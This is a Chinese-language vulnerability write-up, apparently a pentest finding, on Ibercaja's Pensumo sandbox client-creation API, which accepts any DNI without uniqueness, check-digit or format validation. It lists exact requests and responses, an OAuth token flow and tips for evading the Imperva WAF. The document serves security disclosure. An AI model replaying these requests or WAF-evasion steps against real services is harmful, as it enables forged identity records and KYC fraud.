# Pensumo BFF createclient：DNI 唯一性 / 校验位 / 格式三缺

目标：`https://pensumosandbox.ibercaja.es`
入口：`POST /bff/api/clients/pensumo/createclient`
影响：身份/KYC 数据完整性（非 ATO，见「边界」）

## 0. 前置条件

1. **出口**：region-ES 住宅 IP。机房/境外 IP 直接被 Imperva B16。
2. **HTTP 指纹**：`curl_cffi` `impersonate="chrome"`（或真实浏览器）。普通 urllib/requests 易吃挑战页。
3. **一个自助注册的 identity**（任意可收信邮箱即可，无需人工审核）：

```
GET  https://pensumoidentity.ibercaja.es/Account/RegisterWithoutUsername
POST https://pensumoidentity.ibercaja.es/Account/RegisterWithoutUsername
     Email=<可收信邮箱>&Password=<Pwd>&ConfirmPassword=<Pwd>
     &__RequestVerificationToken=<页面同名 hidden 值>
```

4. **换 access_token**（OAuth2 authorization_code + PKCE）：

```
client_id     = Pensumo.App
redirect_uri  = es.ibercaja.pensumoapp:/authenticated
```

授权码登录同一 identity 账号后，用 code_verifier/code 换 token。
后续所有 BFF 请求固定带：

```
Authorization: Bearer <identity access_token>
AppVersion: 9.9.9
Content-Type: application/json   # 仅 POST 需要
```

## 1. 基线：新 identity 还没有客户档案

```
GET /bff/api/clients/me
```

预期（正常，不是报错）：

```
HTTP 500
{"StatusCode":500,"Message":"Error interno, contacte con el administrador del sistema.","MessageFriendly":""}
```

## 2. 提交任意 DNI 建档（核心请求）

```
POST https://pensumosandbox.ibercaja.es/bff/api/clients/pensumo/createclient
Authorization: Bearer <identity access_token>
AppVersion: 9.9.9
Content-Type: application/json

{"name":"Tercera","lastName":"Probe","lastName2":"QA",
 "dni":"11111111H","dateOfBirth":"1992-03-04",
 "phone":"+34600111777","email":"attacker@example.com"}
```

响应：

```
HTTP 200
{}
```

判据：**200 + 空 JSON** 即落库成功；随后 `GET /bff/api/clients/me` 回显刚才提交的档案：

```
HTTP 200
{"name":"Tercera","dni":"11111111H","dateOfBirth":"1992-03-04T00:00:00",
 "email":"attacker@example.com", ...}
```

## 3. 唯一性判定（必须成对验证）

用**第二个** identity（B）提交**已被 A 占用**的 DNI：

- B 的 `POST createclient` → 200 `{}`
- B 的 `GET /clients/me` → 回显 B 自己提交的档案（同一 DNI）
- 回头再 `GET /clients/me`（A）→ 与写入前快照**逐字一致**：`createdDate` / `modifiedDate` / `accountId` 均未变

→ 结论：服务端**无 DNI 唯一性约束**，同一 DNI 可被 N 个 identity 各自持有；同时**不覆盖**原档案（因此不是横向篡改他人档案）。

实测累计：`11111111H` 被 2 个 identity 共用、`11111112L` 被 3 个 identity 共用。

## 4. 格式与校验位判定

| 提交的 DNI | 说明 | 结果 |
|---|---|---|
| `11111111H` | 合法且已被他人使用 | 200 `{}`，/clients/me 回显 |
| `11111112L` | 合法且已被多人使用 | 200 `{}` |
| `12345678A` | 校验位错误（正确应为 `Z`） | 200 `{}`，原样回显 `12345678A` |
| `ABCDEFGH` | 纯字母，非数字 | 200 `{}`，原样回显 `ABCDEFGH` |

→ 无校验位计算、无 `^\d{8}[A-Z]$` 类格式校验，值直接透传进客户档案（后续会流入合同/PDF 与 KYC/签名链）。

## 5. 同 identity 二次提交 = upsert

同一 identity 再次 `POST createclient`：200 `{}`，`createdDate` 不变、`modifiedDate` 更新。据此可反复改写自己档案里的 DNI。

## 6. 失败时的常见原因

- **401 / 403**：漏 `Authorization: Bearer`、漏 `AppVersion`，或 token 过期/换错 client_id。
- **返回 8xx~9xx 字节 `_Incapsula_Resource` HTML**：出口被 Imperva 拦（假阴性），换 region-ES 住宅 + chrome 指纹，不要判定为接口不存在。
- **`/clients/me` 500**：该 identity 尚无档案，正常现象；不是鉴权失败。
- **createclient 4xx**：检查 body 字段名（`name/lastName/lastName2/dni/dateOfBirth/phone/email` 全必填）。
- **/clients/me 返回的不是自己提交的数据**：那才是 ATO 信号，本环境未观察到，需另立 finding 复核。

## 7. 边界与危害定性

- **不构成 ATO**：`/clients/me` 按 identity token 隔离；他人档案不会被覆盖，也读不到他人档案。
- **构成身份数据完整性缺陷**：
  - 可批量伪造任意 DNI 的客户档案；
  - 可把真实客户 DNI 预置到攻击者自控 identity 下；
  - 为后续 Ibercaja 侧「按 DNI 关联/合并」流程留下 ATO 假设（该流程本身未验证，勿当结论使用）。
- 同族风险点：任何「自助注册 → 自行建档」的 BFF 都应测 DNI/证件号唯一性 + 校验位 + 字符集三件事。